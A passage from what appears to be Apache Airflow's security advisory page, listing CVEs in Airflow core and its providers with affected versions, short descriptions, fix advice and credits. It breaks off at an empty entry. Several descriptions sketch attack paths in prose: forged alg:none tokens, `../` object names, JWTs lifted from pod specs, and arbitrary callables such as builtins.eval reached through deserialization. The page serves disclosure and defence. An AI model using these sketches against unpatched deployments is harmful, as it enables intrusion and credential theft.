* https://github.com/apache/airflow/pull/69106
* https://lists.apache.org/thread/70f37q3mwov1vm3zolrfxlzds278c78h


### Credits
* Tran Hieu (h1tr3xnull) (finder)
* Jarek Potiuk (remediation developer)


## Secrets masker: `var.json` Variable values not masked in the Rendered Templates UI ## { #CVE-2026-59244 }

CVE-2026-59244 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-59244) [\[CVE json\]](./CVE-2026-59244.cve.json) [\[OSV json\]](./CVE-2026-59244.osv.json)



_Last updated: 2026-11-03T04:29:03.988Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow&#x27;s secrets masker did not mask `var.json` Variable values whose value is a dict in the Rendered Templates UI — the dict value failed an `isinstance(str)` guard — so a secret stored as a JSON Variable and referenced in a template via `var.json` was displayed in cleartext to any user with access to that task&#x27;s Rendered Templates view. Users are advised to upgrade to apache-airflow 3.3.1 or later, which masks nested Variable values regardless of type.

### References
* https://github.com/apache/airflow/pull/68975
* https://lists.apache.org/thread/fncod6vttfo5fvmfs3h9r8s2kmm9j1n6


### Credits
* Juan Pablo Guereca (@jpgerek) (finder)
* Juan Pablo Guereca (@jpgerek) (remediation developer)


## FAB auth manager: JWT signature verification disabled by default for Azure AD OAuth (`verify_signature` defaults to `False`) ## { #CVE-2026-59243 }

CVE-2026-59243 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-59243) [\[CVE json\]](./CVE-2026-59243.cve.json) [\[OSV json\]](./CVE-2026-59243.osv.json)



_Last updated: 2026-09-16T14:46:01.303Z_

### Affected

* Apache Airflow FAB provider before 3.7.3


### Description

The FAB auth manager&#x27;s Azure AD OAuth login defaulted `verify_signature=False` when decoding the ID token, so an attacker able to present a forged or unsigned (`alg:none`) ID token to the OAuth callback could bypass authentication and log in as an arbitrary user, including one holding the Admin role (CWE-347). Deployments running the FAB auth manager with the Azure AD OAuth login path under its default configuration are affected; the Authentik path already defaulted to `True`. This issue affects `apache-airflow-providers-fab` before 3.7.3. Users are advised to upgrade to `apache-airflow-providers-fab` 3.7.3, which defaults `verify_signature=True`.

### References
* https://github.com/apache/airflow/pull/69374
* https://lists.apache.org/thread/x4784l7z00tl3gw4tv2dmvoon77rxgpl


### Credits
* MalHyuk (finder)
* Jarek Potiuk (remediation developer)


## Arbitrary airflow.* class instantiation on the API server via the XCom deserialize endpoint ## { #CVE-2026-59242 }

CVE-2026-59242 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-59242) [\[CVE json\]](./CVE-2026-59242.cve.json) [\[OSV json\]](./CVE-2026-59242.osv.json)



_Last updated: 2026-11-03T04:29:02.689Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow&#x27;s XCom `GET /api/v2/{...}/xcomEntries/{key}?deserialize=true` endpoint passed a string-literal payload through `BaseXCom.deserialize_value` without the `_check_forbidden_xcom_keys` guard, allowing an authenticated API user with XCom write-and-read access to instantiate arbitrary `airflow.*` classes on the API server (CWE-502). An authenticated user who can write an XCom value and then read it back with `deserialize=true` triggers the unsafe instantiation. Users are advised to upgrade to apache-airflow 3.3.1 or later, which rejects reserved XCom serialization keys submitted as JSON string literals.

### References
* https://github.com/apache/airflow/pull/69378
* https://lists.apache.org/thread/dm0520yhh4mn7qknyoh45r2w6c5qg2mg


### Credits
* localhost-detect (@localhost-detect) (finder)
* Jarek Potiuk (remediation developer)


## Unguarded import_string() of airflow_exc_ser / base_exc_ser exception nodes in BaseSerialization.deserialize enables DAG-author RCE on Scheduler / API Server ## { #CVE-2026-58076 }

CVE-2026-58076 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-58076) [\[CVE json\]](./CVE-2026-58076.cve.json) [\[OSV json\]](./CVE-2026-58076.osv.json)



_Last updated: 2026-11-03T04:29:01.495Z_

### Affected

* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow&#x27;s serialization layer reconstructed exception nodes by calling `import_string()` on a class name taken from the serialized blob and instantiating it with arguments from the same blob, with no restriction on what could be imported. An operator&#x27;s `executor_config` reaches that branch, so a Dag author could place a value there that causes an arbitrary callable to be imported and invoked -- for example `subprocess.check_output`, or `builtins.eval` on the `builtins`-prefixed variant. The code runs in the **Scheduler**, which reconstructs serialized Dags in its normal loop with no request involved, and in the **API server**, on any authenticated read of the Dag such as `GET /api/v2/dags/{dag_id}/details`. Both are components the Airflow security model states must never execute Dag-author code, and both hold the metadata database credentials and the JWT signing secret. No non-default configuration is required. This is a **different sink from CVE-2026-33264**, which covered only the trigger branch of the same deserializer: deployments that upgraded in response to that advisory are still affected through the exception branch and must upgrade again. Users are advised to upgrade to apache-airflow 3.3.1 or later, which restricts the imported class to a subclass of `BaseException`.

### References
* https://github.com/apache/airflow/pull/68511
* https://lists.apache.org/thread/t81p688t15jozxsng8521o60nh2kfsos
* https://www.cve.org/CVERecord?id=CVE-2026-33264


### Credits
* Jan Kahmen (turingpoint), GitHub: @kah-ja (finder)
* Jarek Potiuk (remediation developer)


## Git provider hook defaults to StrictHostKeyChecking=no, disabling SSH host-key verification ## { #CVE-2026-58065 }

CVE-2026-58065 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-58065) [\[CVE json\]](./CVE-2026-58065.cve.json) [\[OSV json\]](./CVE-2026-58065.osv.json)



_Last updated: 2026-09-16T15:05:21.274Z_

### Affected

* Apache Airflow Git provider before 0.4.1


### Description

The Apache Airflow Git provider runs its git-over-SSH operations with `StrictHostKeyChecking=no` by default, disabling SSH host-key verification. An attacker who can intercept the network path between an Airflow worker and the Git server can impersonate the server (man-in-the-middle), capturing the SSH deploy key or injecting malicious repository content. Deployments that use the Git DAG bundle or Git provider to clone over SSH with a deploy key are affected. The fix changes the default to verify host keys; upgrade to apache-airflow-providers-git `0.4.1` or later and configure a `known_hosts` file.

### References
* https://github.com/apache/airflow/pull/69103
* https://lists.apache.org/thread/fjmclngfksz2kp7llpcjxzdz568h0zhc


### Credits
* Siyang Wu (independent researcher) (finder)
* Leowsy-Hashblue (https://dbugs.ptsecurity.com/researchers/Leowsy-Hashblue) (finder)
* Ephraim Anierobi (remediation developer)


## Airflow Variables were not masked in the UI for authenticated users ## { #CVE-2026-54183 }

CVE-2026-54183 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-54183) [\[CVE json\]](./CVE-2026-54183.cve.json) [\[OSV json\]](./CVE-2026-54183.osv.json)



_Last updated: 2026-11-03T04:29:00.373Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.1


### Description

Apache Airflow&#x27;s secrets masker hides values stored under sensitive key names when they are displayed in the UI. The masker&#x27;s recursion-depth limit did not descend into values nested inside a list, tuple, or set beyond that limit, so an Airflow Variable holding such a deeply-nested value was shown unmasked in the Variables UI. The exposure is limited to the UI: any authenticated user who can see the Variable in the UI can already read its full value through the Variables REST API, so this does not disclose data the user could not otherwise obtain — the masking is a shoulder-surfing defense for the UI, not an access-control boundary.<br><br>This is an incomplete-fix follow-up to CVE-2026-42358, whose fix made only the dictionary walk unbounded; lists, tuples, and sets beyond the depth limit remained unmasked in the UI. Deployments that applied the CVE-2026-42358 fix should also upgrade to address this residual case. Upgrade to apache-airflow 3.3.1 or later.

### References
* https://github.com/apache/airflow/pull/68422
* https://lists.apache.org/thread/z5mrdq6c60f2wyx4cc64cj8nv0dxd9lo
* https://www.cve.org/CVERecord?id=CVE-2026-42358


### Credits
* Omkhar Arasaratnam (@omkhar) (finder)
* Jarek Potiuk (remediation developer)


## Audit-log secrets masker redacts by key name only, persisting connection and Variable secrets in cleartext ## { #CVE-2026-50204 }

CVE-2026-50204 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-50204) [\[CVE json\]](./CVE-2026-50204.cve.json) [\[OSV json\]](./CVE-2026-50204.osv.json)



_Last updated: 2026-11-17T15:11:06.674Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow before 3.4.0


### Description

Apache Airflow&#x27;s audit log stored Connection and Variable secret values in cleartext in the `Log.extra` column because the secrets masker matched only on configured sensitive key names. An authenticated low-privilege user with read access to the event-log / audit API — with no prior access to the affected connection or variable — could read those rows and recover the credentials verbatim. Users should upgrade to apache-airflow 3.4.0 or later, which masks these values and restricts the affected audit rows to authorized users. Airflow 2.x is also affected; Airflow 2 has reached end of life and will not receive a fix, so Airflow 2 users should upgrade to Apache Airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/68049
* https://github.com/apache/airflow/pull/70759
* https://lists.apache.org/thread.html/1rfswowf30yck0ql4nhnc5vlk854s8jy


### Credits
* Eunho Kim (finder)
* Jarek Potiuk (remediation developer)


## Path traversal in SFTPHook.retrieve_directory allows local file write outside the destination directory via malicious server-supplied directory-entry names ## { #CVE-2026-50203 }

CVE-2026-50203 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-50203) [\[CVE json\]](./CVE-2026-50203.cve.json) [\[OSV json\]](./CVE-2026-50203.osv.json)



_Last updated: 2026-06-17T01:48:06.460Z_

### Affected

* Apache Airflow SFTP provider before 5.8.1


### Description

A path traversal in the SFTP provider (`SFTPHook.retrieve_directory` / `SFTPOperator(operation=get)`) let a malicious or compromised remote SFTP server write files outside the configured local destination directory via crafted directory-entry names. No Airflow account is required — the attack surface is any deployment downloading directories from an untrusted SFTP server. Upgrade `apache-airflow-providers-sftp` to 5.8.1 or later.

### References
* https://github.com/apache/airflow/pull/67985
* https://lists.apache.org/thread/7f4b284oh44c1n95oq8mh1qc7y1lr9dx


### Credits
* secuholic (finder)
* Venkatraman Kumar (r3dw0lfsec), Securin (finder)
* Jarek Potiuk (remediation developer)


## Path traversal in GCSToSambaOperator via GCS object names ## { #CVE-2026-49818 }

CVE-2026-49818 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-49818) [\[CVE json\]](./CVE-2026-49818.cve.json) [\[OSV json\]](./CVE-2026-49818.osv.json)



_Last updated: 2026-06-10T17:37:51.189Z_

### Affected

* Apache Airflow Samba provider before 4.12.6


### Description

The Apache Airflow Samba provider&#x27;s `GCSToSambaOperator` joined GCS object names to the SMB destination path without a containment check, so an object named with `../` segments resolved a write path outside the configured `destination_path`. An attacker able to write objects into the source GCS bucket — typically an external data producer distinct from the trusted DAG author — could write files to arbitrary locations on the Samba target when the operator ran. Upgrade apache-airflow-providers-samba to 4.12.6 or later, which validates the resolved destination stays within `destination_path`.

### References
* https://github.com/apache/airflow/pull/67857
* https://lists.apache.org/thread/3vs0m3p51psgf54tts18d6336g24x3sf


### Credits
* secuholic (finder)
* Jarek Potiuk (remediation developer)


## Task-instance API exposes secrets in deferred trigger kwargs ## { #CVE-2026-49487 }

CVE-2026-49487 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-49487) [\[CVE json\]](./CVE-2026-49487.cve.json) [\[OSV json\]](./CVE-2026-49487.osv.json)



_Last updated: 2026-11-03T04:28:59.142Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.0


### Description

In Apache Airflow before 3.3.0, the REST API task-instance detail and list<br>endpoints returned a deferred task&#x27;s trigger kwargs without masking. When a<br>deferred operator passed a secret (for example a provider API key) into its<br>trigger, any authenticated user with DAG-scoped task-instance read access for<br>that DAG could read that secret in clear text while the task was deferred.<br>Users should upgrade to apache-airflow 3.3.0 or later, which masks sensitive<br>values in trigger kwargs returned by the API.

### References
* https://github.com/apache/airflow/pull/67868
* https://lists.apache.org/thread/qlw6pozlzlfhkvmbgqsbjlq6vj4v0pc4


### Credits
* Andrew Rukin (Arenadata) (finder)
* Jarek Potiuk (@potiuk) (remediation developer)


## FTP Provider does not protect FTPS data channel (missing PROT_P) ## { #CVE-2026-49486 }

CVE-2026-49486 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-49486) [\[CVE json\]](./CVE-2026-49486.cve.json) [\[OSV json\]](./CVE-2026-49486.osv.json)



_Last updated: 2026-09-16T14:45:46.269Z_

### Affected

* Apache Airflow FTP provider before 3.15.1


### Description

The Apache Airflow FTP provider&#x27;s `FTPSHook.get_conn()` created an `ftplib.FTP_TLS` connection but never called `prot_p()`, so although the control channel was TLS-protected the data channel was transmitted in cleartext. Any deployment using `FTPSHook` or `FTPSFileTransmitOperator` to move files over FTPS exposed file contents and credentials-in-transit to a network attacker able to observe the data connection. Upgrade apache-airflow-providers-ftp to `3.15.1` or later, which issues `PROT P` to encrypt the data channel.

### References
* https://github.com/apache/airflow/pull/67946
* https://lists.apache.org/thread/gwnsxlt9hfj5pc543wxtogbnjdn04xj1


### Credits
* Andrew Rukin (Arenadata) (finder)
* Shubham Raj (remediation developer)


## JWT Token Exposure in KubernetesExecutor Command-Line Arguments ## { #CVE-2026-49298 }

CVE-2026-49298 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-49298) [\[CVE json\]](./CVE-2026-49298.cve.json) [\[OSV json\]](./CVE-2026-49298.osv.json)



_Last updated: 2026-11-03T06:21:06.987Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

A bug in Apache Airflow&#x27;s KubernetesExecutor caused JWT tokens used by worker pods to authenticate against the Execution API to be passed to the worker container as command-line arguments visible in the pod spec. An authenticated UI/API user with Kubernetes read-only access to the cluster (e.g. `pods/get` in the Airflow namespace) could harvest the JWT from `kubectl describe pod` output and then call state-mutating Execution API endpoints — triggering Dag runs, clearing runs, reading or writing Variables / Connections / XComs — as if they were a running task. Affects deployments using the `KubernetesExecutor`. Users are advised to upgrade to `apache-airflow` 3.2.2 or later. This is the airflow-core half of the same vulnerability addressed by [CVE-2026-27173](https://www.cve.org/CVERecord?id=CVE-2026-27173), which shipped the apache-airflow-providers-cncf-kubernetes side of the fix. Deployments that already upgraded `apache-airflow-providers-cncf-kubernetes` to 10.17.0 or later per the CVE-2026-27173 advisory should additionally upgrade `apache-airflow` to 3.2.2 or later to close the core-side surface — the two fixes are complementary, not duplicates.

### References
* https://github.com/apache/airflow/pull/60108
* https://lists.apache.org/thread/wo09vrks8189dzsot39rvrx3vnx102tt


### Credits
* Nikolai Dvoinishnikov (nikdvy@gmail.com) (finder)
* Anton Kuznetsov (piratusxp@gmail.com) (finder)
* Anish Giri (remediation developer)


## Path traversal via GCS object names → local/SFTP filesystem (GCSToSFTPOperator + GCSTimeSpanFileTransformOperator) ## { #CVE-2026-49297 }

CVE-2026-49297 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-49297) [\[CVE json\]](./CVE-2026-49297.cve.json) [\[OSV json\]](./CVE-2026-49297.osv.json)



_Last updated: 2026-07-04T05:57:06.977Z_

### Affected

* Apache Airflow Google provider before 22.2.1


### Description

Apache Airflow&#x27;s Google provider operators `GCSToSFTPOperator` and `GCSTimeSpanFileTransformOperator` joined GCS object names returned by the bucket listing API directly to a destination filesystem path without normalisation or containment check. A user with write access to the source GCS bucket (typically a different trust principal than the DAG author — partner uploads, ingest-only service accounts, public-data buckets) could create an object whose name contains `..` segments and cause the DAG run to write the downloaded blob outside the configured destination (the SFTP `destination_path` for `GCSToSFTPOperator`; the worker-local temp directory for `GCSTimeSpanFileTransformOperator`), enabling overwrite of arbitrary files on the SFTP server or the worker host. Affects deployments that ingest from buckets writable by less-trusted principals. Users are advised to upgrade to `apache-airflow-providers-google` 22.2.1 or later.

### References
* https://github.com/apache/airflow/pull/67667
* https://lists.apache.org/thread/cb5nvoxsj1q7rv878cyqgtg150w0zglq?users@airflow.apache.org


### Credits
* anonymous (finder)
* Jarek Potiuk (remediation developer)


## Per-DAG read bypass discloses co-located DAGs' source via GET /api/v2/dagSources/{dag_id} ## { #CVE-2026-49296 }

CVE-2026-49296 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-49296) [\[CVE json\]](./CVE-2026-49296.cve.json) [\[OSV json\]](./CVE-2026-49296.osv.json)



_Last updated: 2026-11-03T04:28:58.026Z_

### Affected

* Apache Airflow from 3.0.0 before 3.3.0


### Description

Before apache-airflow 3.3.0, a user authorized to read one Dag could disclose the source of other Dags co-located in the same source file. `GET /api/v2/dagSources/{dag_id}` — and the equivalent Dag-source view in the UI — returned the entire source file without redacting Dags the caller was not authorized to read, bypassing per-DAG read authorization. Deployments that co-locate multiple Dags in a single file and rely on per-DAG access control to limit source visibility are affected; single-Dag-per-file deployments are not. Upgrade to apache-airflow 3.3.0 or later.

### References
* https://github.com/apache/airflow/pull/67662
* https://lists.apache.org/thread/qqv41t3oydkn9o14r2rfz1wkdrsp5jzn


### Credits
* Matteo Panzeri (Università di Pavia), GitHub @matte1782 (finder)
* Jarek Potiuk (remediation developer)


## No certificate validation on SMTP STARTTLS connections ## { #CVE-2026-49267 }

CVE-2026-49267 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-49267) [\[CVE json\]](./CVE-2026-49267.cve.json) [\[OSV json\]](./CVE-2026-49267.osv.json)



_Last updated: 2026-11-03T06:21:05.826Z_

### Affected

* Apache Airflow from 2.0.0 before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

Apache Airflow&#x27;s EmailOperator and the underlying `airflow.utils.email` helpers established SMTP STARTTLS connections without verifying the remote certificate when the deployment used `[email] smtp_starttls=True` without `[email] smtp_ssl`. An attacker positioned between the worker and the configured SMTP server (network MITM — typical hostile-network attack-surface for environments where the SMTP relay sits outside the worker&#x27;s trust boundary) could present a self-signed certificate, have the worker complete the STARTTLS handshake silently, and capture the SMTP AUTH credentials and message contents the worker forwarded.<br><br>This CVE covers the **core apache-airflow side** of the same root cause already covered for the SMTP provider by `CVE-2026-41016` (published 2026-04-27, covering `apache-airflow-providers-smtp`). Users who already applied the SMTP-provider fix from CVE-2026-41016 should additionally upgrade `apache-airflow` to 3.2.2 or later to cover the core-side path through `airflow.utils.email`. Affects deployments configured with `smtp_starttls=True` and `smtp_ssl=False` where the SMTP relay is reachable across a less-trusted network segment than the worker.<br><br>Users are advised to upgrade to `apache-airflow` 3.2.2 or later.

### References
* https://github.com/apache/airflow/pull/65346
* https://lists.apache.org/thread/6v2ds757000msmjmovnnqryqzks83ps0


### Credits
* Francis Bergin (@francisbergin) (finder)
* Jarek Potiuk (remediation developer)


## Config API leaks per-key secrets backend kwargs - masker bypass on synthetic options ## { #CVE-2026-48892 }

CVE-2026-48892 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-48892) [\[CVE json\]](./CVE-2026-48892.cve.json) [\[OSV json\]](./CVE-2026-48892.osv.json)



_Last updated: 2026-11-03T04:28:55.780Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.0


### Description

The Config API in Apache Airflow surfaced per-key secrets-backend overrides (environment variables like `AIRFLOW__SECRETS__BACKEND_KWARG__SECRET_ID` and `AIRFLOW__WORKERS__SECRETS_BACKEND_KWARG__SECRET_ID`) as synthetic config options whose option names were not in `sensitive_config_values`, so the masker did not redact them. An authenticated UI/API user with Config read permission could retrieve plaintext secrets-backend credentials (Vault `role_id` / `secret_id`, etc.) from the Config API output. Affects deployments that configure secrets backends via per-key environment overrides. Users are advised to upgrade to `apache-airflow` 3.3.0 or later.

### References
* https://github.com/apache/airflow/pull/67622
* https://lists.apache.org/thread/pq5yy40079h6tzh3fxvw28dd8dbk72hk


### Credits
* Omkhar Arasaratnam (@omkhar) (finder)
* Jarek Potiuk (remediation developer)


## /ui/dependencies scheduling graph leaks unreadable Dag identifiers via trigger/sensor dep.source/dep.target ## { #CVE-2026-48891 }

CVE-2026-48891 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-48891) [\[CVE json\]](./CVE-2026-48891.cve.json) [\[OSV json\]](./CVE-2026-48891.osv.json)



_Last updated: 2026-11-03T04:28:54.677Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.0


### Description

A bug in Apache Airflow&#x27;s `/ui/dependencies` scheduling graph endpoint applied the caller&#x27;s readable-Dag filter to the top-level serialized Dag key but still emitted referenced Dag IDs through the `dep.source` and `dep.target` fields of trigger / sensor dependency entries. An authenticated UI user with read permission on some Dags could enumerate the identifiers of other Dags they were not authorized to read by inspecting the dependency graph for trigger / sensor references. Affects deployments that rely on per-Dag read scoping to keep Dag identifiers private across teams. This is a residual gap in the fix for CVE-2026-28563, which filtered the top-level Dag key but did not propagate the filter into the trigger / sensor dep-source / dep-target fields. Users who already upgraded for CVE-2026-28563 should additionally upgrade to `apache-airflow` 3.3.0 or later to cover the residual trigger / sensor dependency leak.

### References
* https://github.com/apache/airflow/pull/67627
* https://lists.apache.org/thread/wzc8nflg94rq6w8f5tvtlo0o3g4wjrfl
* https://www.cve.org/CVERecord?id=CVE-2026-28563


### Credits
* Mitchell Benjamin / Revamp Studio (finder)
* Jarek Potiuk (remediation developer)


## Bulk JSON Variables bypass should_hide_value_for_key - redact() called without the key ## { #CVE-2026-48828 }

CVE-2026-48828 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-48828) [\[CVE json\]](./CVE-2026-48828.cve.json) [\[OSV json\]](./CVE-2026-48828.osv.json)



_Last updated: 2026-11-03T04:28:53.571Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.3.0


### Description

The Bulk Variables API in Apache Airflow called the redactor without passing the variable&#x27;s key, so the key-based `should_hide_value_for_key` check (which triggers on secret-suffixed key names like `*_password` / `*_token` / `*_secret`) could not fire for JSON-decodable variable values. An authenticated UI/API user with bulk Variable read permission could retrieve plaintext values from JSON variables whose key would otherwise trigger redaction. Affects deployments that store sensitive values in JSON-typed Airflow Variables under secret-suffixed key names. Users are advised to upgrade to `apache-airflow` 3.3.0 or later (the fix landed on `main` after 3.2.2; no 3.2.x backport).

### References
* https://github.com/apache/airflow/pull/67495
* https://lists.apache.org/thread/y9kf314t6dhnv994hr11wj3tbow847yc


### Credits
* Omkhar Arasaratnam (@omkhar) (finder)
* Shubham Raj (@shubhamraj-git) (remediation developer)


## revoke_token() unreachable in FabAuthManager / KeycloakAuthManager logout path ## { #CVE-2026-48726 }

CVE-2026-48726 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-48726) [\[CVE json\]](./CVE-2026-48726.cve.json) [\[OSV json\]](./CVE-2026-48726.osv.json)



_Last updated: 2026-11-03T06:21:04.683Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

A bug in Apache Airflow&#x27;s auth manager logout handling left previously-issued JWT tokens valid after the user clicked logout in the UI: the logout flow for `FabAuthManager` and `KeycloakAuthManager` did not actually reach the underlying `revoke_token()` call, so the JWT remained accepted by the API server until its natural expiry. An attacker holding a previously-issued JWT for a logged-out user could continue to make authenticated API calls as that user. Affects deployments configured with `FabAuthManager` or `KeycloakAuthManager` (the bug does not affect SimpleAuthManager). This is a residual gap in the fix for CVE-2025-57735, which addressed cookie-side invalidation in PR #57992 / PR #61339 but did not cover the provider-side `revoke_token()` reachability in the FAB / Keycloak code paths. Users who already upgraded for CVE-2025-57735 should additionally upgrade to `apache-airflow` 3.2.2 or later to cover the FAB / Keycloak logout paths.

### References
* https://github.com/apache/airflow/pull/67289
* https://www.cve.org/CVERecord?id=CVE-2025-57735
* https://lists.apache.org/thread/630jg4z6cjkv4m2yv2ljgmf1zhdj1vqx


### Credits
* Bernardo Curi (r3ngar_bugado) (finder)
* pierrejeambrun (remediation developer)


## Event Log detail endpoint bypasses DAG-scoped event log permission filter ## { #CVE-2026-46764 }

CVE-2026-46764 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-46764) [\[CVE json\]](./CVE-2026-46764.cve.json) [\[OSV json\]](./CVE-2026-46764.osv.json)



_Last updated: 2026-11-03T06:21:03.531Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

The Event Log detail endpoint `GET /api/v2/eventLogs/{event_log_id}` in Apache Airflow fetched audit-log rows directly by numeric ID after only the generic Audit Log permission check, while the collection endpoint `GET /api/v2/eventLogs` applied per-Dag scoping. An authenticated UI/API user with audit-log read permission for one Dag could retrieve audit-log entries for any other Dag by guessing or enumerating the numeric event log ID. Affects deployments that rely on per-Dag audit-log scoping. Users are advised to upgrade to `apache-airflow` 3.2.2 or later.

### References
* https://github.com/apache/airflow/pull/67112
* https://lists.apache.org/thread/ctrbj7q3m86g4qxmo9ponojgmzrcoqpv


### Credits
* Stoyan Stoyanov Trendafilov (trstoyan), independent security researcher (finder)
* Pierre Jeambrun (@pierrejeambrun) (remediation developer)


## LDAP Filter Injection in FAB Auth Manager _search_ldap reachable via /auth/token ## { #CVE-2026-46745 }

CVE-2026-46745 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-46745) [\[CVE json\]](./CVE-2026-46745.cve.json) [\[OSV json\]](./CVE-2026-46745.osv.json)



_Last updated: 2026-05-25T11:30:22.680Z_

### Affected

* Apache Airflow FAB provider before 3.6.4


### Description

Apache Airflow FAB Auth Manager contains an LDAP filter injection vulnerability (CWE-90) that allows unauthenticated attackers to exfiltrate directory data or bypass authentication. Upgrade to apache-airflow-providers-fab 3.6.4 or later. If immediate upgrade is not possible, disable LDAP authentication until the provider can be updated.

### References
* https://github.com/apache/airflow/pull/66417
* https://lists.apache.org/thread/dvfy0bs181xwsrjrd3y5c55ztbzm8yhh


### Credits
* Venkatraman Kumar (r3dw0lfsec), Securin (finder)
* orbisai0security (automated scanner — Orbis Security AI) (remediation developer)


## Log server JWT authorization bypass via Python lstrip() character stripping allows cross-Dag log access ## { #CVE-2026-45426 }

CVE-2026-45426 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-45426) [\[CVE json\]](./CVE-2026-45426.cve.json) [\[OSV json\]](./CVE-2026-45426.osv.json)



_Last updated: 2026-11-03T06:21:02.351Z_

### Affected

* Apache Airflow from 3.0.0 before 3.2.2


### Description

Exploitation requires the attacker to already be an authenticated Airflow worker holding a valid Log-server JWT issued for at least one Dag. Apache Airflow&#x27;s Log server authorized JWT tokens against Dag IDs by applying Python&#x27;s `str.lstrip()` to the requested path segment when verifying the JWT&#x27;s `sub` claim. `str.lstrip()` strips any of a *set* of characters from the left (not a prefix), so a JWT issued for a Dag named e.g. `dag_a` would authorize log access to any other Dag whose name began with any subset of the characters `{d, a, g, _}` (e.g. `dag_attacker`, `aaaa_target`, `_dag_secret`). Such an authenticated worker could enumerate and read worker logs of other Dags whose names happened to share that character-class prefix, leaking task output and error traces beyond the documented per-Dag isolation boundary. Affects deployments relying on per-Dag log-access scoping (multi-team, shared-executor, shared-worker topologies). Users are advised to upgrade to `apache-airflow` 3.2.2 or later.

### References
* https://github.com/apache/airflow/pull/66749
* https://lists.apache.org/thread/hz1q7vg65vq2h4fobv5ww8tp257fbqj9


### Credits
* Michael Lip (theluckystrike) (finder)
* Jarek Potiuk (@potiuk) (remediation developer)


## SSH host key verification disabled in ComputeEngineSSHHook (paramiko AutoAddPolicy default) ## { #CVE-2026-45361 }

CVE-2026-45361 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-45361) [\[CVE json\]](./CVE-2026-45361.cve.json) [\[OSV json\]](./CVE-2026-45361.osv.json)



_Last updated: 2026-06-01T15:48:33.023Z_

### Affected

* Apache Airflow Google provider before 22.0.0


### Description

Apache Airflow providers-google&#x27;s `ComputeEngineSSHHook` disables SSH host-key verification by default, exposing SSH traffic between an Airflow worker and a Compute Engine VM to in-path network attackers who can intercept or modify the session. Users are advised to upgrade to `apache-airflow-providers-google` 22.0.0 or later.

### References
* https://github.com/apache/airflow/pull/66746
* https://lists.apache.org/thread/3lpj7ppwxp7jtp81rnxk75xvln7qd7h2?users@airflow.apache.org


### Credits
* anonymous (finder)
* Jarek Potiuk (remediation developer)


## Arbitrary import in custom deadline-reference deserialization ## { #CVE-2026-45360 }

CVE-2026-45360 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-45360) [\[CVE json\]](./CVE-2026-45360.cve.json) [\[OSV json\]](./CVE-2026-45360.osv.json)



_Last updated: 2026-11-03T06:21:01.212Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

Apache Airflow&#x27;s scheduler-side deadline-reference decoder (`SerializedCustomReference.deserialize_reference`) imported and dispatched arbitrary class paths drawn from DAG-author-controlled serialized state without an allowlist or plugin-registry gate. A DAG author whose code reaches the scheduler — the default on single-host deployments where the DAG bundle is importable from the scheduler process — could embed a custom `DeadlineReference` whose serialized form named an attacker-controlled module path, causing the scheduler to `import_string(...)` and instantiate that class with a live SQLAlchemy session attached. Affects deployments where DAG-author code is less trusted than the scheduler process. Users are advised to upgrade to `apache-airflow` 3.2.2 or later.

### References
* https://github.com/apache/airflow/pull/66737
* https://lists.apache.org/thread/q227dghjwgfz8xsxrf2pwpz4wk43zm83


### Credits
* Jarek Potiuk (remediation developer)


## Incomplete Redaction of Sensitive Fields in Connection Extra API Response ## { #CVE-2026-45192 }

CVE-2026-45192 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-45192) [\[CVE json\]](./CVE-2026-45192.cve.json) [\[OSV json\]](./CVE-2026-45192.osv.json)



_Last updated: 2026-11-03T06:21:00.059Z_

### Affected

* Apache Airflow before 3.0.0
* Apache Airflow from 3.0.0 before 3.2.2


### Description

